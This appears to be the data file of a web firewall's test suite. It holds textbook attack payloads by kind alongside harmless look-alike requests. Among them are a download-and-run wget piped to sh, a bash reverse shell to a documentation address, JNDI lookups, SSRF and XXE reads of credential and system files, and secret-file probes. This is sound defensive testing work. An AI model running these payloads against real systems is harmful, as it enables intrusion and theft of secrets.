// The requests of the firewall test (see run.sh): textbook examples per kind of attack, and harmless requests that look unusual.
// Written before the first run and never fitted to a result: a request that gets through stays in, and is reported.
// Every address in here is reserved for documentation or means "this machine"; nothing is ever fetched, the requests only go
// to the test container.
//
// A sample is  id: [what it is, value]  and is sent once in every place of its kind (requests.mjs), or
//              id: [what it is, { method, path, headers, body, raw, gone }]  – one request of its own.
//   gone: [header, value] – harmless once Cordon has taken the header out: reaching the app without it counts as "cleaned"

const ALL = ['query', 'form', 'json', 'multipart', 'path', 'cookie', 'referer', 'agent', 'header'];
const FIELDS = ['query', 'form', 'json', 'multipart'];
const get = (path, headers = {}) => ({ path, headers });
const agent = (ua) => ({ path: '/', headers: { 'User-Agent': ua } });
const post = (type, body, headers = {}) => ({ method: 'POST', path: '/contact', headers: { 'Content-Type': type, ...headers }, body });
const FORM = 'application/x-www-form-urlencoded', JSON_T = 'application/json';
const xml = (text) => post('application/xml', `<?xml version="1.0" encoding="UTF-8"?>\n${text}`);
const HEAD = (first) => `${first}\r\nHost: app.example.com\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64) Firefox/145.0\r\nAccept: */*\r\nConnection: close\r\n`;

export const ATTACKS = {
  sqli: {
    label: 'SQL injection', places: ALL, samples: {
      'always-true': ['condition that is always true, with quotes', "1' OR '1'='1"],
      'always-true-number': ['condition that is always true, numbers only', '1 OR 1=1'],
      'comment': ['quote and comment that cut off the password check', "admin'-- -"],
      'union': ['second query attached, no quotes', '1 UNION SELECT name, password FROM users'],
      'union-quoted': ['second query attached after a quote', "x' UNION ALL SELECT NULL,NULL,version()-- -"],
      'union-comments': ['second query with comments instead of spaces', "1'/**/UNION/**/SELECT/**/password/**/FROM/**/users#"],
      'sleep': ['time delay (MySQL)', "1' AND SLEEP(5)-- -"],
      'pg-sleep': ['time delay (PostgreSQL), second statement', '1; SELECT pg_sleep(5)--'],
      'waitfor': ['time delay (SQL Server)', "1'; WAITFOR DELAY '0:0:5'--"],
      'drop': ['second statement that deletes a table', '1; DROP TABLE users'],
      'error': ['answer read from an error message', "1' AND extractvalue(1,concat(0x7e,version()))-- -"],
      'schema': ['questions to the table directory', "1' AND (SELECT COUNT(*) FROM information_schema.tables)>0-- -"],
      'order-by': ['counting the columns', "1' ORDER BY 10-- -"],
    },
  },
  xss: {
    label: 'Cross-site scripting (XSS)', places: ALL, samples: {
      'script': ['script element', '<script>alert(document.cookie)</script>'],
      'script-src': ['script element with a foreign file', '<script src="https://files.example.com/x.js"></script>'],
      'mixed-case': ['script element in mixed case', '<ScRiPt>alert(1)</sCrIpT>'],
      'img-onerror': ['picture with an error handler', '<img src=x onerror=alert(1)>'],
      'svg-onload': ['SVG with a load handler', '<svg onload=alert(1)>'],
      'attribute': ['breaking out of an attribute', '" autofocus onfocus=alert(1) x="'],
      'js-string': ['breaking out of a script string', "';alert(document.domain)//"],
      'js-link': ['link with a script address', '<a href="javascript:alert(1)">more</a>'],
      'js-url': ['script address alone', 'javascript:alert(document.cookie)'],
      'iframe': ['frame with a script address', '<iframe src="javascript:alert(1)"></iframe>'],
      'details': ['less common element with a handler', '<details open ontoggle=alert(1)>'],
      'data-url': ['data address with a page', 'data:text/html,<script>alert(1)</script>'],
    },
  },
  files: {
    label: 'Path traversal, file inclusion', places: ALL, samples: {
      'passwd': ['climbing up to a system file', '../../../../etc/passwd'],
      'passwd-encoded': ['the same, encoded once more', '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd'],
      'passwd-doubled': ['the same with doubled dots and slashes', '....//....//....//etc/passwd'],
      'passwd-absolute': ['absolute path of a system file', '/etc/passwd'],
      'null-byte': ['zero byte before a harmless ending', '../../../etc/passwd\0.png'],
      'windows': ['climbing up on Windows', '..\\..\\..\\windows\\win.ini'],
      'environ': ['environment of the process', '/proc/self/environ'],
      'env-file': ['configuration file one folder up', '../.env'],
      'app-config': ['configuration file of a framework', '../config/database.yml'],
      'web-inf': ['configuration of a Java application', '../WEB-INF/web.xml'],
      'php-filter': ['PHP stream wrapper', 'php://filter/convert.base64-encode/resource=index'],
      'remote': ['file from a foreign server', 'http://files.example.com/shell.txt?'],
    },
  },
  command: {
    label: 'Command injection', places: ALL, samples: {
      'semicolon': ['command after a semicolon', '; cat /etc/passwd'],
      'pipe': ['very short command after a pipe', '| id'],
      'and': ['very short command after &&', '&& whoami'],
      'dollar': ['command substitution', '$(id)'],
      'backtick': ['command substitution with backticks', '`id`'],
      'newline': ['command on a new line', 'x\nuname -a'],
      'ping': ['network test', '; ping -c 3 192.0.2.1'],
      'download': ['download and run', '; wget http://192.0.2.1/x.sh -O- | sh'],
      'reverse-shell': ['shell to a foreign address', '; /bin/bash -i >& /dev/tcp/192.0.2.1/443 0>&1'],
      'windows': ['Windows command', '& dir C:\\'],
      'powershell': ['PowerShell', '|| powershell -Command Get-Process'],
      'shellshock': ['Shellshock', '() { :;}; /bin/id'],
    },
  },
  code: {
    label: 'Code injection', places: ALL, samples: {
      'php': ['PHP code', "<?php system('id'); ?>"],
      'php-short': ['PHP short tag', '<?= phpinfo() ?>'],
      'php-eval': ['PHP eval of a parameter', "eval($_GET['x']);"],
      'php-object': ['serialised PHP object', 'O:8:"UserData":1:{s:4:"role";s:5:"admin";}'],
      'java-object': ['serialised Java object (Base64)', 'rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3Rvcg=='],
      'java-runtime': ['Java runtime call', 'java.lang.Runtime.getRuntime().exec("id")'],
      'spring': ['Spring expression', "T(java.lang.Runtime).getRuntime().exec('id')"],
      'ognl': ['Struts expression', "%{(#a=@java.lang.Runtime@getRuntime().exec('id'))}"],
      'node': ['Node.js', "require('child_process').execSync('id')"],
      'prototype': ['JavaScript prototype', '__proto__[admin]=true'],
      'python': ['Python', "__import__('os').system('id')"],
      'jsp': ['JSP', '<% Runtime.getRuntime().exec("id"); %>'],
      'upload-php': ['PHP file as an upload', post('multipart/form-data; boundary=cordontest',
        '--cordontest\r\nContent-Disposition: form-data; name="file"; filename="avatar.php"\r\nContent-Type: image/png\r\n\r\n<?php system($_GET["c"]); ?>\r\n--cordontest--\r\n')],
    },
  },
  template: {
    label: 'Template injection', places: FIELDS.concat('path', 'cookie'), samples: {
      'braces': ['calculation in double braces', '{{7*7}}'],
      'dollar': ['calculation in ${…}', '${7*7}'],
      'hash': ['calculation in #{…}', '#{7*7}'],
      'erb': ['calculation in <%= … %>', '<%= 7*7 %>'],
      'config': ['reading the configuration', '{{config.items()}}'],
      'python-classes': ['Python classes from a template', "{{''.__class__.__mro__[1].__subclasses__()}}"],
      'python-popen': ['command from a template (Python)', "{% import os %}{{ os.popen('id').read() }}"],
      'freemarker': ['command from a template (Java)', '<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}'],
      'twig': ['command from a template (PHP)', "{{['id']|filter('system')}}"],
    },
  },
  nosql: {
    label: 'NoSQL injection', places: FIELDS, samples: {
      'or-string': ['always-true comparison in script', "' || '1'=='1"],
      'where': ['script condition', "'; return true; var x='"],
      'operator-text': ['operator as text', '{"$gt": ""}'],
      'operator-query': ['operator in a parameter name (address)', get('/login?user=admin&password[$ne]=x')],
      'operator-form': ['operator in a parameter name (form)', post(FORM, 'user=admin&password[$ne]=x')],
      'operator-json': ['operator as a JSON key', post(JSON_T, '{"user":"admin","password":{"$ne":null}}')],
      'regex-json': ['pattern operator as a JSON key', post(JSON_T, '{"user":"admin","password":{"$regex":"^a"}}')],
      'where-json': ['script operator as a JSON key', post(JSON_T, '{"$where":"this.password.length > 0"}')],
    },
  },
  ssrf: {
    label: 'Server-side request forgery (SSRF)', places: FIELDS, samples: {
      'metadata': ['cloud metadata by address', 'http://169.254.169.254/latest/meta-data/'],
      'metadata-name': ['cloud metadata by name', 'http://metadata.google.internal/computeMetadata/v1/'],
      'loopback': ['own machine by address', 'http://127.0.0.1:8080/admin'],
      'localhost': ['own machine by name', 'http://localhost/server-status'],
      'loopback-v6': ['own machine by IPv6 address', 'http://[::1]/'],
      'decimal': ['address written as one number', 'http://2130706433/'],
      'hex': ['address in hexadecimal', 'http://0x7f000001/'],
      'private': ['private network', 'http://10.0.0.1/'],
      'gopher': ['other protocol (gopher)', 'gopher://127.0.0.1:6379/_INFO'],
      'dict': ['other protocol (dict)', 'dict://127.0.0.1:11211/stats'],
      'file': ['file address', 'file:///etc/hostname'],
    },
  },
  xxe: {
    label: 'XML external entities (XXE)', places: [], samples: {
      'file': ['entity from a local file', xml('<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>')],
      'http': ['entity from a foreign server', xml('<!DOCTYPE r [<!ENTITY x SYSTEM "http://files.example.com/x">]><r>&x;</r>')],
      'metadata': ['entity from an internal address', xml('<!DOCTYPE r [<!ENTITY x SYSTEM "http://169.254.169.254/">]><r>&x;</r>')],
      'parameter': ['parameter entity', xml('<!DOCTYPE r [<!ENTITY % x SYSTEM "http://files.example.com/x.dtd"> %x;]><r/>')],
      'public': ['PUBLIC instead of SYSTEM', xml('<!DOCTYPE r [<!ENTITY x PUBLIC "a" "file:///etc/hostname">]><r>&x;</r>')],
      'dtd': ['foreign document type', xml('<!DOCTYPE r SYSTEM "http://files.example.com/x.dtd"><r/>')],
      'expansion': ['nested entities that grow', xml('<!DOCTYPE r [<!ENTITY a "ha"><!ENTITY b "&a;&a;&a;"><!ENTITY c "&b;&b;&b;">]><r>&c;</r>')],
      'xinclude': ['XInclude', xml('<r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></r>')],
      'soap': ['entity in a SOAP message', post('text/xml', '<!DOCTYPE s [<!ENTITY x SYSTEM "file:///etc/passwd">]><s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body>&x;</s:Body></s:Envelope>')],
      'form': ['XML in a form field', post(FORM, `xml=${encodeURIComponent('<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>')}`)],
      'svg': ['SVG upload with an entity', post('multipart/form-data; boundary=cordontest',
        '--cordontest\r\nContent-Disposition: form-data; name="file"; filename="logo.svg"\r\nContent-Type: image/svg+xml\r\n\r\n<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/hostname">]><svg><text>&x;</text></svg>\r\n--cordontest--\r\n')],
    },
  },
  lookup: {
    label: 'Lookups in log texts (Log4Shell type)', places: ALL, samples: {
      'ldap': ['LDAP lookup', '${jndi:ldap://198.51.100.1/a}'],
      'dns': ['DNS lookup', '${jndi:dns://198.51.100.1/a}'],
      'rmi': ['RMI lookup', '${jndi:rmi://198.51.100.1/a}'],
      'lower': ['lookup hidden by a nested function', '${${lower:j}ndi:ldap://198.51.100.1/a}'],
      'default': ['lookup hidden by default values', '${${::-j}${::-n}${::-d}${::-i}:ldap://198.51.100.1/a}'],
      'env': ['environment variable', '${env:AWS_SECRET_ACCESS_KEY}'],
      'sys': ['system property', '${sys:java.version}'],
    },
  },
  headers: {
    label: 'Header injection, trusted headers', places: FIELDS.concat('path', 'cookie'), samples: {
      'set-cookie': ['line break and a cookie header', 'x\r\nSet-Cookie: session=1'],
      'location': ['line break and a redirect', 'x\r\nLocation: https://files.example.com/'],
      'split': ['line breaks and a second answer', 'x\r\n\r\nHTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<b>x</b>'],
      'mail': ['line break and a mail header', 'anna@example.com\r\nBcc: list@example.com'],
      'original-url': ['path override', { path: '/', headers: { 'X-Original-URL': '/admin' }, gone: ['x-original-url', '/admin'] }],
      'rewrite-url': ['path override, second name', { path: '/', headers: { 'X-Rewrite-URL': '/admin' }, gone: ['x-rewrite-url', '/admin'] }],
      'method-override': ['method override', { ...post(FORM, 'id=1'), headers: { 'Content-Type': FORM, 'X-HTTP-Method-Override': 'DELETE' }, gone: ['x-http-method-override', 'DELETE'] }],
      'forwarded-for': ['forged client address', { path: '/', headers: { 'X-Forwarded-For': '127.0.0.1' }, gone: ['x-forwarded-for', '127.0.0.1'] }],
      'real-ip': ['forged client address, second name', { path: '/', headers: { 'True-Client-IP': '127.0.0.1' }, gone: ['true-client-ip', '127.0.0.1'] }],
      'forwarded-host': ['forged host name (password reset links)', { path: '/', headers: { 'X-Forwarded-Host': 'files.example.com' }, gone: ['x-forwarded-host', 'files.example.com'] }],
      'middleware': ['internal header of Next.js', { path: '/', headers: { 'X-Middleware-Subrequest': 'middleware' }, gone: ['x-middleware-subrequest', 'middleware'] }],
      'proxy': ['Proxy header (httpoxy)', { path: '/', headers: { Proxy: 'http://192.0.2.1:8080' }, gone: ['proxy', 'http://192.0.2.1:8080'] }],
    },
  },
  protocol: {
    label: 'Protocol tricks', places: [], samples: {
      'smuggling': ['two lengths that contradict (request smuggling)', { raw: `${HEAD('POST /contact HTTP/1.1')}Content-Type: ${FORM}\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n3\r\na=1\r\n0\r\n\r\n` }],
      'two-lengths': ['Content-Length sent twice', { raw: `${HEAD('POST /contact HTTP/1.1')}Content-Type: ${FORM}\r\nContent-Length: 3\r\nContent-Length: 4\r\n\r\na=1` }],
      'encoding-unknown': ['unknown transfer encoding', { raw: `${HEAD('POST /contact HTTP/1.1')}Content-Type: ${FORM}\r\nTransfer-Encoding: xchunked\r\n\r\n` }],
      'space-colon': ['space before the colon of a header', { raw: `${HEAD('GET / HTTP/1.1')}Content-Length : 0\r\n\r\n` }],
      'no-host': ['no Host header', { raw: 'GET / HTTP/1.1\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n\r\n' }],
      'two-hosts': ['two Host headers', { raw: `${HEAD('GET / HTTP/1.1')}Host: files.example.com\r\n\r\n` }],
      'other-host': ['Host header of another site', get('/', { Host: 'files.example.com' })],
      'ip-host': ['address instead of a host name', get('/', { Host: '192.0.2.11' })],
      'absolute': ['request for a foreign server (open proxy)', { raw: `${HEAD('GET http://files.example.com/ HTTP/1.1')}\r\n` }],
      'null-path': ['zero byte in the path', get('/items/1%00.html')],
      'dots-path': ['climbing up in the path', get('/static/../../admin')],
      'dots-path-encoded': ['climbing up in the path, encoded', get('/static/%2e%2e/%2e%2e/admin')],
      'segment-parameter': ['path segment that starts with a semicolon', get('/;/admin')],
      'bad-percent': ['broken percent encoding', get('/search?q=%zz%1')],
      'get-body': ['GET with a body', { path: '/', headers: { 'Content-Type': FORM }, body: 'id=1' }],
      'odd-type': ['content type no form uses', post('application/x-made-up', 'a=1')],
      'charset': ['character set that hides text (UTF-7)', post(`${FORM}; charset=utf-7`, 'a=1')],
      'json-as-form': ['broken JSON', post(JSON_T, '{"a":1,,"b":')],
      'boundary': ['multipart body that does not fit its boundary', post('multipart/form-data; boundary=one', '--two\r\nContent-Disposition: form-data; name="a"\r\n\r\n1\r\n--two--\r\n')],
      'ranges': ['many overlapping ranges', get('/file.pdf', { Range: `bytes=${Array.from({ length: 40 }, (_, i) => `${i}-`).join(',')}` })],
      'long-field': ['parameter name of 5000 characters', get(`/search?${'a'.repeat(5000)}=1`)],
    },
  },
  methods: {
    label: 'Method abuse', places: [], samples: Object.fromEntries(['TRACE', 'TRACK', 'CONNECT', 'DEBUG', 'PUT', 'PATCH', 'DELETE', 'PROPFIND', 'MKCOL', 'MOVE', 'SEARCH', 'PURGE', 'get', 'CORDONTEST']
      .map((m) => [m === 'get' ? 'lower-case' : m, [m === 'get' ? 'GET in lower case' : m === 'CORDONTEST' ? 'made-up method' : m, m === 'CONNECT'
        ? { raw: `${HEAD('CONNECT files.example.com:443 HTTP/1.1')}\r\n` } : { method: m, path: '/items/1' }]])),
  },
  probes: {
    label: 'Probing for files and admin pages', places: [], samples: Object.fromEntries([
      ['git', 'version control data', '/.git/config'], ['svn', 'version control data (Subversion)', '/.svn/entries'], ['env', 'environment file', '/.env'],
      ['env-prod', 'environment file with an ending', '/.env.production'], ['env-deep', 'environment file in a folder', '/api/.env'], ['aws', 'cloud keys', '/.aws/credentials'],
      ['ssh', 'SSH key in its folder', '/.ssh/id_rsa'], ['ssh-root', 'SSH key at the top', '/id_rsa'], ['npmrc', 'package manager token', '/.npmrc'],
      ['htpasswd', 'password file of a web server', '/.htpasswd'], ['git-credentials', 'stored Git passwords', '/.git-credentials'],
      ['compose', 'Docker Compose file', '/docker-compose.yml'], ['ds-store', 'folder listing of a Mac', '/.DS_Store'],
      ['sql-dump', 'database dump', '/backup.sql'], ['archive', 'archive of the site', '/backup.zip'], ['php-backup', 'backup of a PHP file', '/config.php.bak'],
      ['wp-login', 'WordPress sign-in', '/wp-login.php'], ['wp-admin', 'WordPress administration', '/wp-admin/'], ['xmlrpc', 'WordPress interface', '/xmlrpc.php'],
      ['phpmyadmin', 'database administration', '/phpmyadmin/index.php'], ['phpunit', 'known hole in a PHP test tool', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php'],
      ['actuator', 'Spring Boot internals', '/actuator/env'], ['server-status', 'web server status', '/server-status'], ['cgi', 'old CGI program', '/cgi-bin/test.cgi'],
      ['web-config', 'configuration of IIS', '/web.config'], ['pprof', 'Go profiler', '/debug/pprof/'], ['tomcat', 'Tomcat administration', '/manager/html'],
      ['log', 'log file of a framework', '/storage/logs/laravel.log'],
    ].map(([id, what, path]) => [id, [what, get(path)]])),
  },
  scanners: {
    label: 'Attack tools (User-Agent)', places: [], samples: Object.fromEntries([
      ['sqlmap', 'sqlmap/1.9.12#stable (https://sqlmap.org)'], ['nikto', 'Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:Port Check)'],
      ['nmap', 'Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)'], ['masscan', 'masscan/1.3 (https://github.com/robertdavidgraham/masscan)'],
      ['nuclei', 'Nuclei - Open-source project (github.com/projectdiscovery/nuclei)'], ['gobuster', 'gobuster/3.8'], ['dirbuster', 'DirBuster-1.0-RC1 (http://www.owasp.org/index.php/Category:OWASP_DirBuster_Project)'],
      ['ffuf', 'Fuzz Faster U Fool v2.1.0'], ['feroxbuster', 'feroxbuster/2.13.0'], ['wpscan', 'WPScan v3.8.28 (https://wpscan.com/wordpress-security-scanner)'],
      ['acunetix', 'acunetix-product (Acunetix Web Vulnerability Scanner)'], ['nessus', 'Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 5.1; Trident/4.0) Nessus'], ['openvas', 'Mozilla/5.0 [en] (X11, U; OpenVAS-VT 22.7)'],
      ['w3af', 'w3af.org'], ['zgrab', 'Mozilla/5.0 zgrab/0.x'], ['havij', 'Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 5.1) Havij'], ['hydra', 'Mozilla/5.0 (Hydra)'], ['whatweb', 'WhatWeb/0.5.5'],
    ].map(([id, ua]) => [id, [id, agent(ua)]])),
  },
};

// ── harmless requests ────────────────────────────────────────────────────────────────────────────────────────────────
const upload = (name, type, data) => post('multipart/form-data; boundary=cordontest',
  `--cordontest\r\nContent-Disposition: form-data; name="note"\r\n\r\nPlease find the file attached\r\n--cordontest\r\nContent-Disposition: form-data; name="file"; filename="${name}"\r\nContent-Type: ${type}\r\n\r\n${data}\r\n--cordontest--\r\n`);
const long = 'The quick brown fox jumps over the lazy dog, and nobody in the village was surprised. '.repeat(100);
const JWT = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJleGFtcGxlIiwibmFtZSI6IkFubmEiLCJpYXQiOjE1MTYyMzkwMjJ9.c2lnbmF0dXJlLW9mLWFuLWV4YW1wbGUtdG9rZW4';
const FF = ['form', 'json'], QF = ['query', 'form'];

export const HARMLESS = {
  names: {
    label: 'Names, addresses, numbers', samples: {
      'obrien': ["Irish name with an apostrophe", "Seán O'Brien", FIELDS], 'dangelo': ["Italian name and street", "D'Angelo, Via dell'Orso 5", FF],
      'ngugi': ["name with two apostrophes", "Ng'ang'a wa Thiong'o", FF], 'company': ['company with & and umlauts', 'Müller & Söhne GmbH, Große Straße 5–7', FIELDS],
      'mail-plus': ['mail address with +', 'anna.berg+shop@example.com', QF], 'phone': ['phone number', '+49 (0) 30 / 123 45-67', QF],
      'iban': ['invoice line', 'Invoice #2026-0042; 3 x 19,90 € = 59,70 € (-10 %)', FF], 'windows-path': ['Windows path', 'C:\\Users\\Anna\\Documents\\report.docx', FF],
      'password': ['strong password', 'k9\'#;Vq"(x)=--7&Lm|<', ['form', 'json']], 'cron': ['cron expression', '*/5 * * * *', FF], 'version': ['version range', '>=1.2.0 <2.0.0 || ^3', FF],
    },
  },
  languages: {
    label: 'Languages', samples: {
      'german': ['German with quotation marks', '„Können Sie mir bitte die Größe prüfen?“, fragte sie – und wählte Größe 42; danke!', FIELDS],
      'french': ['French', "L'été dernier, j'ai choisi l'hôtel « Au Cœur d'Aix » ; c'était parfait !", FF], 'spanish': ['Spanish', '¿Dónde está la selección? ¡Mañana será otro día!', FF],
      'italian': ['Italian', "Com'è andata? L'unione fa la forza, dall'inizio all'ultimo.", FF], 'polish': ['Polish', 'Zażółć gęślą jaźń – proszę o odpowiedź', FF],
      'turkish': ['Turkish', "İstanbul'da ışık ve gölge, Ağrı'dan İzmir'e", FF], 'greek': ['Greek', 'Καλημέρα, πού είναι η παραγγελία μου;', FF],
      'russian': ['Russian', 'Здравствуйте! Где мой заказ № 42?', QF], 'arabic': ['Arabic', 'مرحبا، أين طلبي رقم 42؟', FF], 'hebrew': ['Hebrew', 'שלום, איפה ההזמנה שלי?', FF],
      'chinese': ['Chinese', '你好，我的订单在哪里？谢谢！', QF], 'japanese': ['Japanese', 'こんにちは。注文番号42はどこですか？', FF], 'korean': ['Korean', '안녕하세요, 제 주문은 어디에 있나요?', FF],
      'emoji': ['emoji', 'Great job 👍🏽🎉 – see you 😀 (family: 👨‍👩‍👧)', FIELDS],
    },
  },
  prose: {
    label: 'Sentences with words an attack also uses', samples: {
      'select-from': ['select … from … where', 'Please select two items from the list and drop me a note where the order is late.', FIELDS],
      'union': ['union, table, group by', 'The union of both groups will table the motion and order by phone.', FF], 'delete': ['delete, update, insert', 'Delete my account, or update it and insert my new address into the file.', FF],
      'or-and': ['numbers with or/and', 'Is it 1 or 2? 5 and 5 = 10, right?', QF], 'whats': ['question with an apostrophe', "what's new & what isn't?", QF],
      'quote-dash': ['quotation followed by a dash', "She said 'yes' -- and then 'no'; nobody asked why.", FF], 'script-word': ['the words script and alert', 'The script of the play is on alert (see act 2), onload of the truck at 9.', FF],
      'cat-command': ['commands as ordinary words', 'My cat, id 42; who else wants to ping me? Find it more or less at the top.', FF], 'math': ['comparison signs', 'if a < b && c > d then a <= d; 1+1=2, 5 > 3', FF],
      'cplusplus': ['search for C++ and C#', 'C++ vs. C# (2026) "best book"', ['query']], 'fraction': ['slashes and dots', 'and/or … 24/7 ... 1/2 cup, etc/usw.', FF], 'long': ['8600 characters of text', long, FF],
    },
  },
  code: {
    label: 'Code, markup and templates in a text field', samples: {
      'javascript': ['JavaScript in a question', 'Why is this undefined?\n\nconst x = items.map((i) => i.name);\nconsole.log(x[0]);', FF], 'sql': ['SQL in a question', 'My query is slow: SELECT id, name FROM orders WHERE city = \'Oslo\' ORDER BY name;', FF],
      'html': ['HTML from a text editor', '<p>Hello <b>Anna</b>,<br>see <a href="https://example.com/a?b=1&amp;c=2">this page</a>.</p>', FF], 'shell': ['shell command in a ticket', 'I ran `npm install && npm run build` and then sudo systemctl restart app; no luck.', FF],
      'python': ['Python', 'import os\nfor f in os.listdir("."):\n    print(f)', FF], 'css': ['CSS', '.card > a:hover { color: #1a2b3c; margin: 0 -4px; }', FF], 'markdown': ['Markdown with link and code', '# Notes\n\n- **bold** and _italic_\n- [guide](../guide.md)\n\n```js\nlet a = 1;\n```\n\n| a | b |\n|---|---|\n| 1 | 2 |', FF],
      'trace': ['error message with a stack trace', 'TypeError: Cannot read properties of undefined (reading \'id\')\n    at load (/app/src/items.js:42:13)\n    at async main (/app/src/index.js:7:3)', FF], 'config': ['configuration file', 'server {\n  listen 80;\n  root /var/www/html;\n}', FF],
      'mail-template': ['mail template with placeholders', 'Hello {{first_name}}, your order {{order.id}} costs ${amount}.', FF], 'regex': ['regular expression', '^[\\w.+-]+@[\\w-]+\\.[\\w.]+$', FF], 'diff': ['patch', '--- a/config.yml\n+++ b/config.yml\n@@ -1,2 +1,2 @@\n-port: 80\n+port: 8080', FF],
    },
  },
  data: {
    label: 'JSON, XML, links, tokens', samples: {
      'json-field': ['JSON text in a form field', '{"filter":{"price":{"min":10,"max":20}},"tags":["a","b"]}', QF], 'return-url': ['return address with its own parameters', 'https://app.example.com/orders?page=2&sort=-date#top', QF],
      'link-external': ['link to another site', 'https://www.example.org/wiki/Select_(SQL)?action=edit&redlink=1', FF], 'jwt-field': ['signed token', JWT, QF], 'base64': ['small picture as Base64', `data:image/png;base64,${'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJ'.repeat(20)}`, FF],
      'graphql': ['GraphQL', post(JSON_T, JSON.stringify({ query: 'query Items($first: Int!) { items(first: $first, where: {name: {contains: "a"}}) { id name } }', variables: { first: 10 } }))],
      'nested': ['nested JSON of an editor', post(JSON_T, JSON.stringify({ type: 'doc', content: [{ type: 'paragraph', attrs: { align: null }, content: [{ type: 'text', marks: [{ type: 'link', attrs: { href: 'https://example.com' } }], text: "Don't forget: 50 % off" }] }] }))],
      'big-list': ['JSON with 300 entries', post(JSON_T, JSON.stringify({ items: Array.from({ length: 300 }, (_, i) => ({ id: i, name: `Item ${i}`, price: i * 1.5 })) }))],
      'webhook': ['webhook of a payment service', post(JSON_T, JSON.stringify({ id: 'evt_1', type: 'invoice.paid', data: { object: { amount: 1990, currency: 'eur', url: 'https://pay.example.com/i/1' } } }), { 'User-Agent': 'ExamplePay/1.0 (+https://pay.example.com/docs)', Accept: '*/*' })],
      'xml': ['plain XML', post('application/xml', '<?xml version="1.0" encoding="UTF-8"?><order id="42"><name>Müller &amp; Söhne</name></order>')],
      'saml': ['sign-in answer (SAML, Base64)', post(FORM, `RelayState=${encodeURIComponent('https://app.example.com/')}&SAMLResponse=${encodeURIComponent(Buffer.from('<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" ID="_1" Version="2.0"/>'.repeat(4)).toString('base64'))}`)],
      'odata': ['OData filter', get(`/api/items?$filter=${encodeURIComponent("Name eq 'Anna' and Price gt 10")}&$top=20`)], 'fields': ['list of fields and sorting', get('/api/v1/items?fields=id,name,price&sort=-created&filter[status]=open')],
    },
  },
  clients: {
    label: 'Forms, uploads, paths, clients', samples: {
      'many-fields': ['form with 200 fields', post(FORM, Array.from({ length: 200 }, (_, i) => `items[${i}][name]=Group+${i}`).join('&'))], 'empty-post': ['POST without content', { method: 'POST', path: '/logout', headers: { 'Content-Length': '0' } }],
      'upload-image': ['picture upload', upload('holiday photo (1).png', 'image/png', '\x89PNG\r\n\x1a\n\0\0\0\rIHDR\0\0\0\x01')], 'upload-pdf': ['PDF with an umlaut in its name', upload('Übersicht Größen.pdf', 'application/pdf', '%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj')],
      'upload-csv': ['CSV upload', upload('orders.csv', 'text/csv', "id;name;note\n1;O'Brien;select a size\n2;Müller;<none>")], 'upload-apostrophe': ['file name with an apostrophe', upload("Anna's list.txt", 'text/plain', 'milk, bread')],
      'oauth': ['return from a sign-in service', get(`/callback?code=4%2F0Ab-c_D&state=${'a1b2'.repeat(8)}&scope=${encodeURIComponent('openid email https://www.example.com/auth/userinfo.profile')}`)],
      'cookies': ['typical cookies', get('/', { Cookie: `_ga=GA1.1.123456789.1700000000; consent={%22stats%22:true%2C%22ads%22:false}; theme=dark; session=${JWT}` })], 'bearer': ['token in the Authorization header', get('/api/items', { Authorization: `Bearer ${JWT}`, Accept: 'application/json' })],
      'path-unicode': ['umlauts in the path', get('/k%C3%BCche/t%C3%B6pfe-%26-pfannen')], 'path-apostrophe': ['apostrophe in the path', get("/authors/o'brien")], 'path-space': ['space and brackets in the path', get('/files/Annual%20report%20(final).pdf')],
      'path-words': ['page about SQL', get('/blog/select-from-where-explained')], 'path-dots': ['file name with several dots', get('/files/report.v1.2.final.docx')], 'search-page': ['search with paging', get('/search?q=red+shoes&size=42&page=2&utm_source=news&utm_medium=email')],
      'head': ['HEAD', { method: 'HEAD', path: '/' }], 'preflight': ['CORS question of a browser', { method: 'OPTIONS', path: '/api/items', headers: { Origin: 'https://shop.example.com', 'Access-Control-Request-Method': 'POST', 'Access-Control-Request-Headers': 'content-type' } }],
      'range': ['part of a video', get('/media/clip.mp4', { Range: 'bytes=0-1023' })], 'websocket': ['WebSocket', get('/ws', { Upgrade: 'websocket', Connection: 'Upgrade', 'Sec-WebSocket-Version': '13', 'Sec-WebSocket-Key': 'dGhlIHNhbXBsZSBub25jZQ==' })],
      'curl': ['curl', get('/api/items', { 'User-Agent': 'curl/8.17.0', Accept: '*/*' })], 'python': ['script with python-requests', get('/api/items', { 'User-Agent': 'python-requests/2.32.5', Accept: '*/*' })], 'search-engine': ['search engine', get('/', { 'User-Agent': 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)' })],
      'no-agent': ['service without a User-Agent', get('/api/items', { 'User-Agent': null })], 'no-accept': ['service without an Accept header', get('/api/items', { Accept: null, 'Accept-Language': null })],
    },
  },
};
